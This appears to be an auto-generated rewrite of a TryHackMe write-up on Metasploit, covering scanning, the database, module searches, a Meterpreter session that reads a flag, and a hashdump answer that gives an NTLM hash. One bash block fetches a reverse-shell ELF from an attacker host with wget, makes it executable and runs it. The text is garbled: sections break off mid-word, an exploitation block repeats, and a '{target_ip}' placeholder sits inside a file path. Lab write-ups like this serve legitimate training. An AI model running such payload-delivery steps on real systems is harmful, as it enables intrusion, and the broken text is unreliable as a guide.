# Metasploit Exploitation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FDFE2C81A4CAB3FA`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Metasploit Exploitation.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Metasploit%20Exploitation.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

In this room, we will learn how to use Metasploit for vulnerability scanning and exploitation. We will also cover how the database feature makes it easier to manage penetration testing engagements with a broader scope. Finally, we will look at generating payloads with msfvenom and how to start a Meterpreter session on most target platforms. More specifically, the topics we will cover are: How to scan target systems using Metasploit. How to use the Metasploit database feature. How to use Metasploit to conduct a vulnerability scan. How to use Metasploit to exploit vulnerable services on target systems. How msfvenom can be used to create payloads and obtain a Meterpreter session on the target s

## Concept

Metasploit allows you to quickly identify some critical vulnerabilities that could be considered as “low hanging fruit”. The term “low hanging fruit” usually refers to easily identifiable and exploitable vulnerabilities that could potentially allow you to gain a foothold on a system and, in some cases, gain high-level privileges such as root or administrator. Finding vulnerabilities using Metasploit will rely heavily on your ability to scan and fingerprint the target. The better you are at these stages, the more options Metasploit may provide you. For example, if you identify a VNC service running on the target, you may use the search function on Metasploit to list useful modules. The result

## Objective

Reproduce the documented solution for Metasploit Exploitation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Scanning
- The Metasploit Database
- Vulnerability Scanning
- Exploitation

## Tools

nmap, burpsuite, wget, python, file, john, radare2

## Phases

### recon: Scanning

Port Scanning Metasploit has a number of modules to scan open ports on the target system and network. You can list potential port scanning modules available using the search portscan command. Search portscan msf6 > search portscan Matching Modules ================ Name Disclosure Date Rank Check Description 0 auxiliary/scanner/http/wordpress_pingback_access normal No Wordpress Pingback Locator 1 auxiliary/scanner/natpmp/natpmp_portscan normal No NAT-PMP External Port Scanner 2 auxiliary/scanner/

**Expected:** ┌──(kali㉿kali)-[~/Downloads/learning_metasploit]
└─$ sudo su                                
[sudo] password for kali: 
┌──(root㉿kali)-[/home/kali/Downloads/learning_metasploit]
└─# msfconsole                                                                         
                                                  
Call trans opt: received. 2-19-98 13:24:18 REC:Loc
                                                                                           
     Trace program: running                                                                
                                                                                           
           wake up, Neo...                                                                 
        the matrix has you                                                                 
      follow the white rabbit.

          knock, knock, Neo.

                        (`.         ,-,
                        ` `.    ,;' /
                         `.  ,'/
...
msf6 auxiliary(scanner/portscan/tcp) > search udp_sweep

Matching Modules
================

   #  Name                                   Disclosure Date  Rank    Check  Description
   -  ----

### analysis: The Metasploit Database

While it is not required when interacting with a single target on TryHackMe, an actual penetration testing engagement will likely have several targets. Metasploit has a database function to simplify project management and avoid possible confusion when setting up parameter values. Attention: To replicate the examples below, please select Kali Linux under the AttackBox menu (see the screenshot below). You will first need to start the PostgreSQL database, which Metasploit will use with the followin

**Expected:** root@kali:~# systemctl start postgresql
root@kali:~# msfdb init
[i] Database already started
[+] Creating database user 'msf'
[+] Creating databases 'msf'
[+] Creating databases 'msf_test'
[+] Creating configuration file '/usr/share/metasploit-framework/config/database.yml'
[+] Creating initial database schema
/usr/share/metasploit-framework/vendor/bundle/ruby/2.7.0/gems/activerecord-{target_ip}/lib/active_record/connection_adapters/abstract_adapter.rb:84: warning: deprecated Object#=~ is called on Integer; it always returns nil
root@kali:~# msfconsole
                                                  

                                   .,,.                  .
                                .\$$$$$L..,,==aaccaacc%#s$b.       d8,    d8P
                     d8P        #$$$$$$$$$$$$$$$$$$$$$$$$$$$b.    `BP  d888888p
                  d888888P      '7$$$$\""""''^^`` .7$$$|D*"'```         ?88'
  d8bd8b.d8p d8888b ?88' d888b8b            _.os#$|8*"`   d8P       ?8b  88P
  88P`?P'?P d8b_,dP 8

### recon: Vulnerability Scanning

Metasploit allows you to quickly identify some critical vulnerabilities that could be considered as “low hanging fruit”. The term “low hanging fruit” usually refers to easily identifiable and exploitable vulnerabilities that could potentially allow you to gain a foothold on a system and, in some cases, gain high-level privileges such as root or administrator. Finding vulnerabilities using Metasploit will rely heavily on your ability to scan and fingerprint the target. The better you are at these

Documented artifact:
msf5 auxiliary(scanner/smb/smb_ms17_010) > search vnc

Matching Modules
================

   #   Name                                                 Disclosure Date  Rank       Check  Description
   -   ----                                                 ---------------  ----       -----  -----------
   0   auxiliary/admin/vnc/realvnc_41_bypass                2006-05-15       normal     No     RealVNC NULL Authentication Mode Bypass
   1   auxiliary/scanner/http/thinvnc_traversal             2019-10-16       normal     No     ThinVNC Directory Traversal
   2   auxiliary/scanner/vnc/ard_root_pw                                     normal     No     Apple Remote Desktop Root Vulnerability
   3   auxiliary/scanner/vnc/vnc_login                                       normal     No     VNC Authentication Scanner
   4   auxiliary/scanner/vnc/vnc_none_auth                                   normal     No     VNC Authentication None Detection
   5   auxiliary/server/captu

### exploitation: Exploitation

As the name suggests, Metasploit is an exploitation framework. Exploits are the most populated module category. Metasploit version details =[ metasploit v5.0.101-dev] =[ 2048 exploits - 1105 auxiliary - 344 post] =[ 562 payloads - 45 encoders - 10 nops] =[ 7 evasion] You can search exploits using the search command, obtain more information about the exploit using the info command, and launch the exploit using exploit. While the process itself is simple, remember that a successful outcome depends

Documented artifact:
meterpreter > search -f flag.txt
Found 1 result...
    c:\Users\Jon\Documents\flag.txt (15 bytes)
(go to cd users\jon\documents)
meterpreter > cat flag.txt
THM-5455554845

**Expected:** root@kali:~# msfconsole
                                                  

                                   .,,.                  .
                                .\$$$$$L..,,==aaccaacc%#s$b.       d8,    d8P
                     d8P        #$$$$$$$$$$$$$$$$$$$$$$$$$$$b.    `BP  d888888p
                  d888888P      '7$$$$\""""''^^`` .7$$$|D*"'```         ?88'
  d8bd8b.d8p d8888b ?88' d888b8b            _.os#$|8*"`   d8P       ?8b  88P
  88P`?P'?P d8b_,dP 88P d8P' ?88       .oaS###S*"`       d8P d8888b $whi?88b 88b
 d88  d8 ?8 88b     88b 88b  ,88b .osS$$$$*" ?88,.d88b, d88 d8P' ?88 88P `?8b
d88' d88b 8b`?8888P'`?8b`?88P'.aS$$$$Q*"`    `?88'  ?88 ?88 88b  d88 d88
                          .a#$$$$$$"`          88b  d8P  88b`?8888P'
                       ,s$$$$$$$"`             888888P'   88n      _.,,,ass;:
                    .a$$$$$$$P`               d88P'    .,.ass%#S$$$$$$$$$$$$$$'
                 .a$###$$$P`           _.,,-aqsc#SS$$$$$$$$$$$$$$$$$$$$$$$$$$'
              ,
...
What is the NTLM hash of the password of the user "pirate"? (Use hashdump)
*8ce9a3ebd1647fcc5e04025019f4b875*

### Msfvenom 

Msfvenom, which replaced Msfpayload and Msfencode, allows you to gene

### exploitation: Exploitation (command 2)

As the name suggests, Metasploit is an exploitation framework. Exploits are the most populated module category. Metasploit version details =[ metasploit v5.0.101-dev] =[ 2048 exploits - 1105 auxiliary - 344 post] =[ 562 payloads - 45 encoders - 10 nops] =[ 7 evasion] You can search exploits using the search command, obtain more information about the exploit using the info command, and launch the exploit using exploit. While the process itself is simple, remember that a successful outcome depends

```bash
wget http://{target_ip}:8000/rev_shell.elf
--2022-08-24 18:01:47--  http://{target_ip}:8000/rev_shell.elf
Connecting to {target_ip}:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 207 [application/octet-stream]
rev_shell.elf: Permission denied

Cannot write to ‘rev_shell.elf’ (Permission denied).
sudo su
[sudo] password for murphy:
root@ip-10-10-89-18:/# cd /home
root@ip-10-10-89-18:/home# cd /tmp
root@ip-10-10-89-18:/tmp# ls
systemd-private-0ea197bc09f44febba16b0aa7056381b-systemd-resolved.service-XEI4wQ
systemd-private-0ea197bc09f44febba16b0aa7056381b-systemd-timesyncd.service-XVao8J
root@ip-10-10-89-18:/tmp# wget http://{target_ip}:8000/rev_shell.elf
--2022-08-24 18:04:35--  http://{target_ip}:8000/rev_shell.elf
Connecting to {target_ip}:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 207 [application/octet-stream]
Saving to: ‘rev_shell.elf’

rev_shell.elf          100%[===========================>]     207  --.-KB/s    in 0s

2022-08-24 18:04:35 (28.0 MB/s) - ‘rev_shell.elf’ saved [207/207]

root@ip-10-10-89-18:/tmp# ls
rev_shell.elf
systemd-private-0ea197bc09f44febba16b0aa7056381b-systemd-resolved.service-XEI4wQ
systemd-private-0ea197bc09f44febba16b0aa7056381b-systemd-timesyncd.service-XVao8J
root@ip-10-10-89-18:/tmp# chmod 777 rev_shell.elf
root@ip-10-10-89-18:/tmp# ls
rev_shell.elf
systemd-private-0ea197bc09f44febba16b0aa7056381b-systemd-resolved.service-XEI4wQ
systemd-private-0ea197bc09f44febba16b0aa7056381b-systemd-timesyncd.service-XVao8J
root@ip-10-10-89-18:/tmp# ./rev_shell.elf (use this after run exploit in msfconsole)
```

**Expected:** root@kali:~# msfconsole
                                                  

                                   .,,.                  .
                                .\$$$$$L..,,==aaccaacc%#s$b.       d8,    d8P
                     d8P        #$$$$$$$$$$$$$$$$$$$$$$$$$$$b.    `BP  d888888p
                  d888888P      '7$$$$\""""''^^`` .7$$$|D*"'```         ?88'
  d8bd8b.d8p d8888b ?88' d888b8b            _.os#$|8*"`   d8P       ?8b  88P
  88P`?P'?P d8b_,dP 88P d8P' ?88       .oaS###S*"`       d8P d8888b $whi?88b 88b
 d88  d8 ?8 88b     88b 88b  ,88b .osS$$$$*" ?88,.d88b, d88 d8P' ?88 88P `?8b
d88' d88b 8b`?8888P'`?8b`?88P'.aS$$$$Q*"`    `?88'  ?88 ?88 88b  d88 d88
                          .a#$$$$$$"`          88b  d8P  88b`?8888P'
                       ,s$$$$$$$"`             888888P'   88n      _.,,,ass;:
                    .a$$$$$$$P`               d88P'    .,.ass%#S$$$$$$$$$$$$$$'
                 .a$###$$$P`           _.,,-aqsc#SS$$$$$$$$$$$$$$$$$$$$$$$$$$'
              ,
...
What is the NTLM hash of the password of the user "pirate"? (Use hashdump)
*8ce9a3ebd1647fcc5e04025019f4b875*

### Msfvenom 

Msfvenom, which replaced Msfpayload and Msfencode, allows you to gene

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Metasploit Exploitation.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Metasploit%20Exploitation.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
